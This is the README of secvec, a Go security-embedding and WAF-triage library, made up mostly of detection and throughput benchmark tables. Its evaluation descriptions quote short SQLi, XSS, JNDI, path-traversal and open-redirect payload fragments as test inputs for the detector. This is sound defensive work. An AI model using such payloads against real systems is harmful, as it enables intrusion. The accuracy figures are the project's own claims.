<p align="center">
  <img src="site/assets/img/hero-banner.svg" alt="secvec — 线速可解释安全套娃向量、风险分诊、边缘防 DDoS 与可训练聚类引擎" width="900">
</p>

# secvec

[![CI](https://github.com/yaklang/secvec/actions/workflows/ci.yml/badge.svg)](https://github.com/yaklang/secvec/actions/workflows/ci.yml)
[![Pages](https://github.com/yaklang/secvec/actions/workflows/deploy-pages.yml/badge.svg)](https://github.com/yaklang/secvec/actions/workflows/deploy-pages.yml)
[![Go Reference](https://pkg.go.dev/badge/github.com/yaklang/secvec.svg)](https://pkg.go.dev/github.com/yaklang/secvec)
[![Release](https://img.shields.io/github/v/release/yaklang/secvec?color=a8241c)](https://github.com/yaklang/secvec/releases)
[![License: MIT](https://img.shields.io/badge/license-MIT-E23B2E.svg)](LICENSE)

**简体中文** · [在线基准官网 (`yaklang.io/secvec`)](https://yaklang.io/secvec/) · [256 维可解释白皮书](docs/DIMENSIONS.md) · [误报/漏报根因与训练报告](docs/TRAINING_FP_FN_ANALYSIS.md) · [实战示例集](examples/README.md)

`secvec`（`github.com/yaklang/secvec`）是一个面向 **WAF/NDR 旁路观测、MITM 代理流量审计、SOC 告警优先级分诊、边缘高密攻击防 DDoS 熔断以及未知流量聚类打标** 的高吞吐、高可解释安全向量化（Security Embedding）与纯 Go 轻量级可训练分类引擎。

它彻底摆脱了传统 MiniLM / BERT / ONNX 推理在安全流量场景下的 **“高延迟、黑盒不可解释、1024B 截断漏检、无法适应特殊二进制/混淆载荷”** 四大痛点——底层基于 [`github.com/yaklang/minirehs`](https://github.com/yaklang/minirehs)（C99 16-bucket Fat Teddy SIMD + Glushkov 位并行 `BackendMVS` + Go 原生 `minirehs/ragel` 算子链组合子编译器），无需 GPU、无需 Python/ONNX 运行时，在**单文件 Go 二进制**内将任意长度参数、超长文档/代码、HTTP 双向报文与 L4/TLS/DNS/会话时序遥测统一编码进**协议栈三层严格嵌套的套娃向量空间**：

$$\text{PVec}(64) \subset \text{PVec2x}(128) \subset \text{PVec4x}(256)$$

> **一句话实测摘要（`feat/v025` 迭代版，全部数据可通过 §6 命令在本机 100% 复现）**：
> - **误报率（FPR）**：27 类零模板重叠 Holdout（`N=675`，15,435 条训练样本 + 自聚合多质量中心）准确率 **`100.00%`（`675/675`）**、正常误报率 **`0.00%` (`0/247`)**、高迷惑难负例误报率 **`0.00%` (`0/141`)**；完全未接触训练器的 `wild_holdout` 真实复杂语料（`N=1,845`）总误报率仅 **`0.38% (7/1,845)`**；第三方 `Nemesida WAF Bypass` 良性集 **`0.00% (0/7)`**、`Wallarm GoTestWAF` 良性集 **`2.13% (1/47)`**。
> - **检出率与第三方 WAF 基准验证**：`wild_holdout` 未见攻击（`N=1,709`）检出率 **`93.86%`**、精确 CWE 家族命中 **`81.74%`**（`AtkSSRF` **`100.00%`**、`AtkPathTraversal` **`99.79%`**、`AtkXSS` **`99.32%`**、`AtkSSTI` **`98.08%`**）；第三方未见 **`Wallarm GoTestWAF`** 检出 **`98.25%`**（严格零重叠 **`98.15%`**，`CMDi/CRLF/SQLi/LFI/LDAP` 全 **`100%`**、`XSS 98.18%`）、**`Nemesida WAF Bypass`** 检出 **`97.26%`**（严格零重叠 **`96.89%`**，`CMDi/LFI/SQLi/SSTI` 全 **`100%`**、`0.00%` FPR）；`5KB ~ 48KB` 长文夹带检出 **`98.50% (197/200)`**、字节定位 **`98.00% (196/200)`**。
> - **单核与多核吞吐**：短载荷端到端向量化+推理零堆分配（**`0 B/op, 0 allocs/op`**）；`64KB` 长文档流式全扫在 2 核 Xeon 2.3GHz 即达 **`581 ~ 779 Mbps`**（16 核 M1 Ultra 达 **`11.20 ~ 21.85 Gbps`**）；已隔离 DDoS 攻击源单核短路仅 **`42.7 ns` [M1] / `125.2 ns` [Xeon]**。
> - **极致轻量与自适应质心**：`PVec2x (128d)` 白盒可解释维度提升至 **`96/128 (75.0%)`**；内置全栈 5 个预训练 `.svmodel` 总体积仅 **`296.2 KB`**（`payload.svmodel` 仅 `103.7 KB`，含 27 类 **`181` 个自适应自聚合质量中心**）；15,435 样本纯 Go CPU 全量稀疏加速重训仅需 **`33.5 秒`**，在线增量学习并自动合并冗余质心 **`< 1 ms`**。

---

## 0. 工程决策自评矩阵与非阻断架构定位

### 0.1 一页纸能力与生产就绪矩阵（Capability & GA Matrix）

| 评估维度 | 核心技术指标 | 最新实测值 | 证据 / 本机复现入口 | 生产判定 |
| --- | --- | --- | --- | :---: |
| **部署与体积** | 运行时依赖 / 内嵌模型总大小 | **无 GPU · 无 ONNX · 无 Python**；5 个全栈 `.svmodel` 合计 **`303,322 B`（`296.2 KB`）** | `assets/*.svmodel` + `CGO_ENABLED=1` 静态编译 | ✅ 可直接嵌入网关/探针 |
| **套娃数学契约** | 三层前缀比特级恒等 & 白盒占比 | `p4x.To2x() == p2x` 且 `p2x.ToPVec() == pvec` **100% 比特级成立**；`128d` 白盒 **`96/128 (75.0%)`** | `TestMatryoshkaPrefixIdentityAndSQ8` | ✅ 64/128/256d 自由升降维 |
| **标准集误报率** | 27 类零模板重叠 Holdout FPR | **正常 `0.00%` (`0/247`)** · **难负例 `0.00%` (`0/141`)** · **`128d Acc = 100.00%` / `Macro-F1 = 1.0000`** | `TestHoldoutBenchmarkQualityGates` | ✅ 零过拟合模板泄漏 |
| **野生集误报率** | `wild_holdout` 复杂真实业务语料 FPR | **`0.38%` (`7/1,845`)**：JSON/散文 **`0.00%`**、源码 **`0.23%`**、安全博客 **`0.28%`**、`.min.js` **`0.92%`** | `examples/04_wild_github_audit -split=wild_holdout` | ✅ 免疫代码/文章大面积误报 |
| **第三方 WAF 基准** | `GoTestWAF` + `Nemesida WAF Bypass` | **`GoTestWAF` `98.25%` 检出 / `2.13%` FPR**（零重叠 `98.15%`）；**`Nemesida` `97.26%` 检出 / `0.00%` FPR** | §1.4.1 第三方 WAF 绕过基准对比表 | ✅ 覆盖主流 WAF 绕过向量 |
| **管理面防自锁** | 正则/WAF 规则 & 配置/日志 & 反夹带 | **`40/40` 正则规则** + **`30/30` 配置日志** 归入无 CWE 良性类；**`32/32` 外壳夹带 100% 拦截** | `TestBenignRegexAndTextBlockClassificationAndAntiSmuggling` | ✅ 策略下发/日志回放不自锁 |
| **野生集检出/漏报** | `wild_holdout` 未见攻击 Recall / FNR | **总检出 `93.86%` (`1,604/1,709`) · 精确家族 `81.74%`**（SSRF/JNDI/CRLF `100%`、LFI `99.8%`、XSS `99.3%`） | §1.4 逐家族表 + 105 条漏报白盒根因透明拆解 | ✅ 边界清晰、无黑盒幻觉 |
| **超长文档定位** | `5KB ~ 48KB` 非围栏中后段夹带定位 | **威胁检出 `98.50%` (`197/200`)** · **字节区间 `[ByteStart, ByteEnd)` 定位 `98.00%` (`196/200`)** | `TestLongDocumentGenreAndNeedleLocalization` | ✅ 消灭 `1024B` 截断盲区 |
| **单核推理性能** | `PredictFast2x` / `64KB` 流式全扫 | `181` 质心 `PredictFast2x` 仅 **`14.6 µs` [Xeon 2.3GHz]**；`64KB` 2 核 Xeon 达 **`581 ~ 779 Mbps`** | `go test -bench=... -benchmem` | ✅ 零分配亚十微秒级响应 |
| **内存与 GC** | 热路径堆分配次数与字节数 | `EmbedPayload2x` + `PredictFast2x` + `Streaming64KClean` + `EdgeGuard` 全程 **`0 B/op, 0 allocs/op`** | `go test -bench=. -benchmem` | ✅ 零 GC 停顿抖动 |
| **边缘防 DDoS** | `64KB` 炸弹自检隔离 + 后续短路耗时 | 首包自检 `HighDensityBomb` 即刻封禁 IP；后续同 IP 洪泛 **`42.7 ns` [M1] / `125.2 ns` [Xeon]** | `TestEdgeGuardAntiDDoSQuarantineAndCooldown` | ✅ 固定 `~320KB` 内存防打爆 |
| **自适应质心训练** | 稀疏加速训练 / 质心自聚合 / 增量吸收 | `15,435` 样本纯 Go CPU 训练 **`33.5s`**；自适应多质心分裂+自聚合（`CompactPrototypes`）+ 增量 **`<1 ms`** | §5 完整扩展接口与 `examples/02` | ✅ 闭环自演进无需外部训练器 |

### 0.2 架构定位与生产联动边界（非阻断风险评分 & 分诊底座）

> [!IMPORTANT]
> **`secvec` 定位为“非阻断（Non-Blocking）”高可解释安全向量化、连续风险评分、告警富化分诊、边缘旁路防 DDoS 画像隔离与无监督聚类引擎，而非单凭单一 `IsAttack` 布尔阈值直接硬拦截业务的独立线上阻断器。**

- **为什么这样设计？** 在真实互联网流量中，统计特征空间存在客观的语法重叠边界（例如研发后台提交合法原生 `SELECT` 报表查询、无攻击词元的纯自然语言角色扮演越狱、或仅含 `4~7` 字节的孤立模糊测试短词）。
- **最佳实践架构**：
  1. **海量日志/流量四级可信分诊（Triage）**：消费 `pred.TriageTier()`（`T4_Critical >= 0.90` 误报占比仅 `0.06%`，`T3_High [0.80, 0.90)` 结合 `T4` 即可过滤 `84.25%` 外部灰区噪声）与中文直读解释 `pred.BriefCN()`；
  2. **参数级与字节偏移级精准归因**：由 `AnalyzeHTTP()` 输出精确的恶意参数位置 `ParamHits`（`query` / `body` / `json` / `cookie` / `header`），由 `AnalyzeDocumentTopN()` 输出长文档中非围栏异常段落的 `[ByteStart, ByteEnd)` 与主导算子链 `DominantChain`；
  3. **单包语义 + 会话级 `EdgeGuard` 协同阻断**：需要触发线上封禁/限速时，将 `secvec` 高置信分（`T3/T4`）、`EdgeGuard` 跨 CWE 滑动窗口累计分、`HighDensityBomb` 高密炸弹标志、`256d Attacker.Score` 与精确语法解析器/规则引擎联合裁决。

---

## 1. 用户最关心的核心指标：误报率（FPR）与漏报率（FNR）全量实测

安全团队选型检测引擎时最核心的两个问题是：**“复杂正常业务流量会不会误报炸锅？”** 与 **“真实变形攻击漏了多少、为什么漏？”**。以下全部指标均在严格隔离、零模板泄漏的盲测集上实跑得出（完整方法学详见 [`docs/TRAINING_FP_FN_ANALYSIS.md`](docs/TRAINING_FP_FN_ANALYSIS.md)）。

### 1.1 全栈 8 个维度模型零模板重叠 Holdout 评测总表（61 类分类体系）

训练集与 Holdout 严格按种子模板哈希 `idx % 4 == 3` 隔离（**零模板重叠**）。其中 Payload 空间涵盖 **27 类**（16 类有 CWE 攻击家族 + 11 类无 CWE 正交良性锚点，训练集扩展至 **`15,435`** 条，含自聚合多质量中心 **`181`** 个；Holdout `N = 675`，含 `247` 条正常样本与 `141` 条高迷惑难负例）：

| 评测模型与维度层级 | 分类数 | 训练集 | Holdout | 总体准确率 (Acc) | 全类 Macro-F1 | 攻击类 Macro-F1 | **正常误报率 (Benign FPR)** | **难负例误报率 (Hard-Neg FPR)** | 模型文件体积 |
| --- | :---: | :---: | :---: | :---: | :---: | :---: | :---: | :---: | :---: |
| **`Matryoshka PVec2x (128d)`（默认内置 `payload.svmodel`）** | 27 | 15,435 | 675 | **100.00%** | **1.0000** | **1.0000** | **`0.00%` (0/247)** | **`0.00%` (0/141)** | `106,186 B` |
| **`Full-Stack PVec4x (256d)`（全栈 256 维载荷模型）** | 27 | 15,435 | 675 | **100.00%** | **1.0000** | **1.0000** | **`0.00%` (0/247)** | **`0.00%` (0/141)** | — |
| **`Standalone PVec (64d)`（独立 64 维极速初筛模型）** | 27 | 15,435 | 675 | **98.52%** | **0.9840** | **0.9854** | **`0.00%` (0/247)** | **`0.00%` (0/141)** | — |
| **`m128.Downgrade(64d)`（128d 免重训无损裁剪至 64d）** | 27 | — | 675 | **97.93%** | **0.9756** | **0.9776** | **`0.00%` (0/247)** | **`0.00%` (0/141)** | — |
| **`HTTP RequestClass (128d)`（`request.svmodel`）** | 8 | 1,500 | 500 | **100.00%** | **1.0000** | **1.0000** | **`0.00%` (0/420)** | — | `40,418 B` |
| **`HTTP ResponseClass (128d)`（`response.svmodel`）** | 9 | 750 | 250 | **100.00%** | **1.0000** | **1.0000** | **`0.00%` (0/190)** | — | `39,917 B` |
| **`HTTP TrafficClass (128d)`（`traffic.svmodel`）** | 8 | 750 | 250 | **100.00%** | **1.0000** | **1.0000** | **`0.00%` (0/120)** | — | `40,122 B` |
| **`Transport WireClass (256d)`（`wire.svmodel`）** | 9 | 252 | 84 | **100.00%** | **1.0000** | **1.0000** | **`0.00%` (0/36)** | **`0.00%` (0/36)** | `76,679 B` |

### 1.2 真实复杂业务负样本误报率（FPR）分体裁盲测（`wild_holdout`，`N = 1,845`）

传统特征模型在遇到**内含 `select`/`delete`/`<script>` 字符串常量的前端 `.min.js` 打包文件**、**多语言工程源代码**以及**包含 ```` ``` ```` 漏洞复现 PoC 代码块的安全研究长文**时误报率往往高达 `15% ~ 40%`。`secvec` 在完全未接触训练器、按源文件哈希严格隔离的 `1,845` 条真实复杂负样本上（默认 `SensitivityBalanced`）：

| 真实复杂负样本体裁 (`Genre`) | 样本来源与形态特征 | 盲测样本数 | 误报条数 (FP) | **实测误报率 (FPR)** | 抗误报核心机制 |
| --- | --- | :---: | :---: | :---: | --- |
| **`structured`（大型结构化业务报文）** | OpenAPI 大型 JSON、复杂嵌套 GraphQL 查询、带签名 JWT | 372 | **0** | **`0.00%`** | 括号/引号全长配平校验 + `suppress_clean_struct` |
| **`prose`（多语种自然语言对话）** | 含 SQL/运维词汇的中英文客服工单、评论与搜索词 | 150 | **0** | **`0.00%`** | 元音/高字节散文熵 + URL 解码后散文还原 `suppress_prose` |
| **`source_code`（多语言工程源码）** | Go / TypeScript / Python / Java / C99 / SQL DDL / `git diff` | 430 | **1** | **`0.23%`** | 跨段模块语法一致性 `SourceCodeCoherence` + `suppress_source_code` |
| **`tech_article`（含代码块安全博客/HTML）** | 真实安全研究 Markdown 与编译后 HTML（内含大量 SQLi/XSS 代码块） | 351 | **1** | **`0.28%`** | 单遍 Ragel 围栏状态门控 `FencedAttackRatio >= 0.80` + `suppress_article_html` |
| **`minified_js`（生产 `.min.js` 打包产物）** | `256B ~ 64KB` Webpack / Vite / Rollup / Monaco / CodeMirror 包 | 542 | **5** | **`0.92%`** | 段间低变异系数 `MinifiedJSCoherence`（残余 5 条均为 `codemirror/mode/shell` 等内嵌完整 `$(echo ...)` 词法高亮样例） |
| **总计（`wild_holdout` 全部正常样本）** | **五大真实业务高难体裁全集** | **1,845** | **7** | **`0.38%`** | **监督 MLP 屏蔽黑盒 Sketch 列，100% 杜绝 Hash 碰撞误报** |

### 1.3 管理面“防自锁”专项：无 CWE 正则/防御规则、运维配置/日志与外壳反夹带盲测（`N = 102`）

安全运营后台下发自定义 WAF 正则、导入 Suricata/`SecRule`/YARA 规则库或推送含 `127.0.0.1` 的 `nginx.conf` / 访问日志时，若被检测引擎误判为攻击会导致管理面自锁死与 `EdgeGuard` 误封基础设施 IP；而若简单放行 `^...$` 或配置文件，又会被攻击者用来包裹注入载荷绕过检测：

| 专项评测集 | 样本数 | 覆盖高对抗场景 | 验收红线 | **实测结果** |
| --- | :---: | --- | --- | :---: |
| **1. 业务正则与 WAF/IDS/YARA 防御规则** | **40** | Email/UUID/CIDR/环视/命名捕获正则 + **20 条内含密集 `union select` / `<script>` / `${jndi:` / `../etc/passwd` / `rO0AB` 的 CRS 正则、ModSecurity `SecRule`、Suricata 与 YARA 规则** | `IsAttack == false` 且 `CWE == ""` 且精确命中 `BenignRegexRule` | **`40 / 40 (100.00%)`** · `0` 误报 · `0` CWE 污染 |
| **2. 运维配置文件 / 结构化日志 / CLI 表** | **30** | INI / YAML / `nginx.conf` / `redis.conf` / `haproxy.cfg`（含 `127.0.0.1`、`select_timeout`、`union-east-2`）+ ISO-8601/`logfmt`/Syslog/Nginx 访问日志 + `docker ps` / `kubectl` / `netstat` 状态表 | `IsAttack == false` 且 `CWE == ""` 且精确命中 `BenignConfigLog` | **`30 / 30 (100.00%)`** · `0` 误报 · `0` CWE 污染 |
| **3. HTTP 管理接口（Form + JSON）提交** | **2 组** | `x-www-form-urlencoded` 与 `application/json`（含 `\\n`、`\\"` 转义的多行配置与 Suricata 规则）端到端 `AnalyzeHTTP` | `len(httpRep.ParamHits) == 0` | **`0 ParamHits`（100% 零堆分配穿透放行）** |
| **4. 规则/配置外壳伪装夹带对抗集** | **32** | `^1' UNION ALL SELECT...--$`、`^<svg onload=alert(1+1)>$`、`/<img src=x onerror=confirm(1+1)>/i`、Suricata/`SecRule`/YARA 提前闭合后拼接 Shell/XSS、INI/日志行内夹带 `${jndi:...}` 与 SQLi | `IsAttack == true` 且 `CWE != ""`（严禁被新抑制器洗白） | **`32 / 32 (100.00% 检出，0 绕过)`** |

### 1.4 真实野生攻击检出率（Recall）与漏报率（FNR）逐家族明细（`wild_holdout`，`N = 1,709`）

在来自 `SecLists`、`PayloadsAllTheThings`、`OWASP CRS` 回归集与 `nuclei-templates` 真实 CVE 的 `1,709` 条完全未见攻击载荷上，**总威胁检出率 `93.86%`（`1,604 / 1,709`），总漏报率（FNR）`6.14%`（`105 / 1,709`）**，精确 CWE 家族归因率 **`81.74%`**（较 `v0.2.4` 提升 `+3.33%`）：

| 攻击类别 (`PayloadClass`) | CWE / ATT&CK | 盲测样本数 | 检出数 (TP) | 漏报数 (FN) | **威胁检出率 (Recall)** | **漏报率 (FNR)** | 精确家族命中率 | 漏报边界与技术说明 |
| --- | :---: | :---: | :---: | :---: | :---: | :---: | :---: | --- |
| **`AtkSSRF`** | `CWE-918` / `T1190` | 74 | 74 | 0 | **`100.00%`** | **`0.00%`** | **`93.24%`** | 独立 `d[87] sub_url_authority_risk` 区分 IMDS/混淆 IP 与公网 URL |
| **`AtkJNDI`** | `CWE-917` / `T1190` | 9 | 9 | 0 | **`100.00%`** | **`0.00%`** | **`100.00%`** | 3 遍 `${lower:...}` / `${::-j}` / `$\{::-j\}` 展开，满分清零 |
| **`AtkCRLF`** | `CWE-113` / `T1190` | 4 | 4 | 0 | **`100.00%`** | **`0.00%`** | **`100.00%`** | 独立 `d[85] sub_crlf_header_split` 覆盖逆序/UTF-8 截断 `%E5%98%8D` |
| **`AtkPathTraversal`** | `CWE-22` / `T1083` | 481 | 480 | 1 | **`99.79%`** | **`0.21%`** | **`91.48%`** | 覆盖双编码、UTF-8 超长编码（`%C0%AE`/`%C0%AF`）、Windows UNC 共享 |
| **`AtkXSS`** | `CWE-79` / `T1059.007` | 442 | 439 | 3 | **`99.32%`** | **`0.68%`** | **`98.42%`** | 覆盖标签逃逸、ZWSP/Bidi/CSS 十六进制、`<x>` 分割、模板字面量等绕过 |
| **`AtkSSTI`** | `CWE-1336` / `T1190` | 156 | 153 | 3 | **`98.08%`** | **`1.92%`** | `57.69%` | 覆盖 Jinja2/Twig/Freemarker/Smarty/Spring SpEL 反射与算术探针 |
| **`AtkOpenRedirect`** | `CWE-601` / `T1566.002` | 80 | 72 | 8 | **`90.00%`** | **`10.00%`** | `28.75%` | 独立 `d[84] sub_open_redirect` 覆盖 `//evil`、`/\evil`、`@` 权威欺骗 |
| **`AtkSQLi`** | `CWE-89` / `T1190` | 194 | 173 | 21 | **`89.18%`** | **`10.82%`** | **`88.14%`** | 覆盖 ZWSP/`\",\"` 分割、MySQL `JSON_EXTRACT`/`JSON_DEPTH` 注入 |
| **`AtkNoSQLiLDAPi`** | `CWE-943` / `T1190` | 8 | 7 | 1 | **`87.50%`** | **`12.50%`** | `87.50%` | 覆盖 `$ne`/`$where`/`$regex`、LDAP 通配符与 `:2.5.13.` OID 注入 |
| **`AtkCodeWebShell`** | `CWE-94` / `T1505.003` | 40 | 33 | 7 | **`82.50%`** | **`17.50%`** | `80.00%` | 未报项主要为孤立冷门函数名（如 `printf(foo)`、`strip_tags`） |
| **`AtkXXE`** | `CWE-611` / `T1190` | 50 | 41 | 9 | **`82.00%`** | **`18.00%`** | `78.00%` | 覆盖 `DOCTYPE`/`ENTITY`/`xi:include`/`xs:include`/`xsi:schemaLocation` |
| **`AtkCMDi`** | `CWE-78` / `T1059` | 123 | 97 | 26 | **`78.86%`** | **`21.14%`** | `51.22%` | 覆盖 Shell 空引号/双反斜杠/花括号拼接；未报项为无分隔符模糊词 |
| **`AtkDeserialization`** | `CWE-502` / `T1190` | 19 | 13 | 6 | **`68.42%`** | **`31.58%`** | `63.16%` | 剩余 6 条为 `java.lang.Object` 等基础 JDK 类名 |
| **`AtkPromptInjection`** | `CWE-1427` / `T1059` | 29 | 9 | 20 | **`31.03%`** | **`68.97%`** | `10.34%` | 未报项为不含指令覆盖锚点的纯散文式故事角色扮演 |
| **长文夹带攻击专项 (`5KB~48KB`)** | 跨家族中后段注入 | **200** | **197 检出 / 196 定位** | 3 / 4 | **`98.50%` 检出 / `98.00%` 定位** | **`1.50%`** | — | `AnalyzeDocument` 返回精确异常段 `[ByteStart, ByteEnd)` |

#### 1.4.1 第三方开源 WAF 绕过基准盲测（Wallarm GoTestWAF & Nemesida WAF Bypass）

为验证在第三方真实 WAF 评测集上的对抗泛化能力，我们在不训练 `GoTestWAF` 的前提下直接评测了 `wallarm/gotestwaf` 与 `nemesida-waf/waf_bypass`（同时披露剔除共享 `SecLists` 经典字符串后的**严格零重叠子集**）：

| 第三方 WAF 基准集 | 评测范围 | 攻击检出率 (Recall) | 精确 CWE 家族命中 | **良性误报率 (Benign FPR)** | 重点家族实测表现 |
| --- | :---: | :---: | :---: | :---: | --- |
| **`Wallarm GoTestWAF`** | 全集 (`114` 攻 / `47` 良) | **`98.25%`** *(较 v0.2.4 `+21.06%`)* | **`86.84%`** *(较 v0.2.4 `+24.56%`)* | **`2.13%` (1/47)** | `CMDi / CRLF / SQLi / LFI / LDAP` 全部 **`100%`** · `XSS 98.18%` · `XXE 88.89%` |
| **`Wallarm GoTestWAF`（严格零重叠）** | 去重 (`108` 攻 / `47` 良) | **`98.15%`** | **`87.04%`** | **`2.13%` (1/47)** | 108 条完全未见攻击仅漏 2 条（仅 `[Host: type: {[` 1 误报） |
| **`Nemesida WAF Bypass`** | 全集 (`511` 攻 / `7` 良) | **`97.26%`** *(较 v0.2.4 `+15.07%`)* | **`83.76%`** *(较 v0.2.4 `+18.20%`)* | **`0.00%` (0/7)** | `CMDi / LFI / SQLi / SSTI` 全部 **`100%`** · `NoSQL/LDAP 97.3%` · `XSS 97.2%` · `SSRF 95.8%` |
| **`Nemesida WAF Bypass`（严格零重叠）** | 去重 (`450` 攻 / `7` 良) | **`96.89%`** | **`82.44%`** | **`0.00%` (0/7)** | 450 条完全未见 WAF 绕过向量保持 `96.89%` 检出与 `0` 误报 |

> **为什么不把剩余 105 条漏报（如 `"like"`、`java.lang.Object`、`printf(foo)`）强行塞进正样本过拟合？**
> 白盒归因显示，剩余 105 条单包漏报主要包括：`35` 条无任何危险原语的纯字典词/基础类名、`20` 条弱激活边界态、`17` 条纯自然语言角色扮演、`10` 条 `<= 7B` 单字符微探针以及 `7` 条配平结构化无操作符载荷。**若在单字符串层强判这些通用短词为高危攻击，将直接摧毁正常搜索框与 Java/PHP 业务流量的 `<0.5%` 低误报底线**。在真实攻防中，这类模糊字典爆破必然伴随同源 IP 高频参数变异与 `4xx/500` 响应，由 `secvec` 的 **`EdgeGuard` 滑动窗口累计分**与 **`256d WireHighFreqFuzzer` 会话层**在数包内秒级锁定。

### 1.5 生产告警分诊四级水位指南（`TriageTier()` · 31,822 条外部 OOD 实测校准）

在 `31,822` 条外部大规模 OOD 混合流量（共产生 `11,503` 条原始告警，`ROC-AUC = 0.8479`）与 `3,554` 条 `wild_holdout` 样本上，可直接按 `pred.TriageTier()` 分流消费：

| 分诊等级 (`TriageTier()`) | 校准可信度门槛 | 外部 31.8K OOD 精确率 (Precision / 误报占比 FDR) | `wild_holdout` 真实攻击精确率 | 生产网关与 SOC 消费建议 |
| :--- | :---: | :---: | :---: | :--- |
| **`T4_Critical`** | **`>= 0.90`** | **`99.94%`**（`1,572 TP : 1 FP`，FDR 仅 **`0.06%`**） | **`100.00%`**（`0 FP`） | **极高确定性**：直通 P0 实时告警，或联动精确规则即时阻断 |
| **`T3_High`** | **`[0.80, 0.90)`** | **`97.06%`**（FDR `2.94%`；`T3+T4` **过滤掉 `84.25%` 的外部误报**） | **`99.72%`** | **主力高可信告警池**：优先入池分诊，计入 `EdgeGuard` 高权重风险分 |
| **`T2_Review`** | **`[0.55, 0.80)`** 且 `AttackProb >= 0.60` | `68.2% ~ 78.1%`（合法原生 `SELECT` 多落在此区间） | **`98.20%`** | **灰区复核池**：叠加 HTTP 响应状态码/回显耦合度二次确认，不单独阻断 |
| **`T1_LowNoise`** | `< 0.55` 或 `AttackProb < 0.60` | `< 71%`（当 `AttackProb < 0.55` 时 `90.62%` 为碰撞弱信号） | — | **静默审计 / 聚类池**：仅落盘 `128B SQ8` 向量供 `ClusterAndTag2x` 离线聚簇 |

---

## 2. 单核表现、多核并发扩展性与双架构吞吐基准（`CGO_ENABLED=1`）

### 2.1 单核延迟与吞吐基线（Apple M1 Ultra `arm64` vs Intel Xeon `x86_64`）

以下分别为 **Apple M1 Ultra（`darwin/arm64`）** 与云服务器常见的 **Intel(R) Xeon(R) @ 2.30GHz（`linux/amd64`）** 单核（`-cpu=1`）实测结果：

| 核心操作基准项 | Apple M1 Ultra 单核耗时 | Apple M1 Ultra 单核吞吐 | Intel Xeon 2.3GHz 单核耗时 | Intel Xeon 单核吞吐 | **热路径堆分配 (`benchmem`)** |
| --- | :---: | :---: | :---: | :---: | :---: |
| **`EdgeGuardShortCircuitDDoS`（已隔离 DDoS IP 零分配短路）** | **`42.73 ns`** | **`~2,340 万 QPS/core`** | `~127 ns` *(2c)* | `~787 万 QPS` *(2c)* | **`0 B/op · 0 allocs/op`** |
| **`CascadeFunnelFastScalar` / `AnalyzePayloadFast`（纯数字/UUID 门控）** | **`1.84 µs`** | **`~54.3 万 QPS/core`** | `3.45 µs` | `~29.0 万 QPS/core` | **`0 B/op · 0 allocs/op`** *(Fast)* |
| **`Predict2xFastZeroAlloc`（纯 128d 27 类混合 MLP+原型推理）** | **`4.59 µs`** | **`~21.8 万 QPS/core`** | `10.23 µs` | `~9.78 万 QPS/core` | **`0 B/op · 0 allocs/op`** |
| **`Predict2xRichExplain`（含 TopK + 白盒 TopDrivers + 中文解释）** | `6.89 µs` | `~14.5 万 QPS/core` | `17.15 µs` | `~5.83 万 QPS/core` | `2,080 B/op · 18 allocs/op` |
| **`Short512EmbedAndPredictFast`（端到端向量化 + 27 类分类）** | **`10.41 µs`** | **`~96,025 QPS/core`** | `22.60 µs` | `~44,248 QPS/core` | **`0 B/op · 0 allocs/op`** |
| **`DissectHTTPFlow2x128`（HTTP 报文零拷贝解析 + 全参数向量化）** | `24.39 µs` | `~41,000 flows/s/core` | `54.51 µs` | `~18,347 flows/s/core` | `14.8 KB/op · 75 allocs/op` |
| **`AnalyzeHTTPFullFlow`（HTTP 全参数 + 3 模型 + 攻击源归因）** | `70.74 µs` | `~14,136 flows/s/core` | `122.9 µs` | `~8,137 flows/s/core` | `35.4 KB/op · 203 allocs/op` |
| **`Long32KBDocumentScan`（32KB 生产代码/长文零截断全扫）** | **`401.6 µs`** | **`81.12 MB/s` (`649 Mbps`)** | `~680 µs` | `~48 MB/s` (`384 Mbps`) | **`0 B/op · 0 allocs/op`** |
| **`Streaming64KClean`（64KB `.min.js` 流式全扫 + 推理）** | `727.6 µs` | **`90.08 MB/s` (`721 Mbps`)** | `~1,320 µs` | `~50 MB/s` (`406 Mbps`) | **`0 B/op · 0 allocs/op`** |
| **`Streaming64KDenseAttackTopN`（64KB 高密攻击炸弹 Top-3 早退）** | **`369.3 µs`** | **`177.5 MB/s` (`1.42 Gbps`)** | `~775 µs` | `~84 MB/s` (`675 Mbps`) | `1,792 B/op · 1 alloc/op` |
| **`Streaming64KSubchainFlood`（64KB 对抗子链洪泛 + 隐藏针检出）** | `758.9 µs` | **`86.35 MB/s` (`691 Mbps`)** | `~1,460 µs` | `~45 MB/s` (`358 Mbps`) | **`0 B/op · 0 allocs/op`** |

### 2.2 多核并发扩展性实测（`1 → 2 → 4 → 8 → 16 → 20` 核 Scaling Curve）

在同一台 **Apple M1 Ultra（16 颗高性能核 + 4 颗高能效核 = 20 逻辑核，`go test -cpu=1,2,4,8,16,20 -benchtime=500ms`）** 上，`secvec` 展现出极高的无锁线性扩展效率：

| 并发核数 (`GOMAXPROCS`) | 短载荷端到端推理 (`Short512EmbedAndPredictParallel`) | `64KB` 干净 `.min.js` 流式全扫 (`Streaming64KClean`) | `64KB` 高密攻击 `Top-3` 流式早退 (`Streaming64KDenseAttackTopN`) | `64KB` 对抗子链洪泛防算力放大 (`Streaming64KSubchainFlood`) | 扩展加速比（16P 核 / 20 全核） |
| :---: | :---: | :---: | :---: | :---: | :---: |
| **`1 Core`（单核基线）** | `95,850 QPS` (`10.43 µs`) | `90.08 MB/s` (**`0.72 Gbps`**) | `177.46 MB/s` (**`1.42 Gbps`**) | `86.35 MB/s` (**`0.69 Gbps`**) | `1.00×` |
| **`2 Cores`** | `188,537 QPS` (`5.30 µs`) | `182.06 MB/s` (**`1.46 Gbps`**) | `344.10 MB/s` (**`2.75 Gbps`**) | `170.78 MB/s` (**`1.37 Gbps`**) | **`1.97× ~ 2.02×`** |
| **`4 Cores`** | `368,596 QPS` (`2.71 µs`) | `357.72 MB/s` (**`2.86 Gbps`**) | `695.96 MB/s` (**`5.57 Gbps`**) | `337.19 MB/s` (**`2.70 Gbps`**) | **`3.85× ~ 3.97×`** |
| **`8 Cores`** | `727,802 QPS` (`1.37 µs`) | `705.92 MB/s` (**`5.65 Gbps`**) | `1,359.71 MB/s` (**`10.88 Gbps`**) | `667.17 MB/s` (**`5.34 Gbps`**) | **`7.59× ~ 7.84×`** |
| **`16 Cores`（全性能核）** | **`1,352,082 QPS`** (`739.6 ns`) | **`1,345.40 MB/s` (`10.76 Gbps`)** | **`2,528.26 MB/s` (`20.23 Gbps`)** | **`1,288.58 MB/s` (`10.31 Gbps`)** | **`14.11× ~ 14.94×`（>93% 核效率）** |
